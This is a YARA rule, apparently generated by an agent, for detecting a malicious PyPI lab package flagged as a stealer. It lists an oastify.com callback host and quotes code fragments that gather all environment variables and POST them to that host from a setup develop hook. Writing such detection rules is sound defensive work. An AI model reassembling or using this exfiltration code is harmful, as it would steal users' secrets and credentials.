rule CMP198_PyPI_lab_artifacts_revshell
{
    meta:
        description = "Sinh tu dong tu bao cao agent CMP198 (IOC va ma co bang chung)"
        author = "agent"
        date = "2026-12-31"
        hash = "34692ac08d2b8d042c7a890f55a077cd7c0b915882d2752cb99d4063defc3548"
        package = "artifact-lab-3-package-b55680cd==0.1.1"
        behavior = "stealer"
    strings:
        $ioc0 = "8hqnqd3insnk7efz3iiokreih9n0brzg.oastify.com" ascii wide nocase
        $ioc0_b64 = "8hqnqd3insnk7efz3iiokreih9n0brzg.oastify.com" base64
        $near0 = "encoded_data = urllib.parse.urlencode(data).encode()" ascii
        $near1 = "url = 'http://8hqnqd3insnk7efz3iiokreih9n0brzg.oastify.com'" ascii
        $near2 = "data = dict(os.environ)" ascii
        $near3 = "req = urllib.request.Request(url, data=encoded_data)" ascii
        $near4 = "urllib.request.urlopen(req)" ascii
        $near5 = "develop.run(self)" ascii
        $near6 = "notmalfunc()" ascii
    condition:
        filesize < 2MB and (any of ($ioc*) or 5 of ($near*))
}
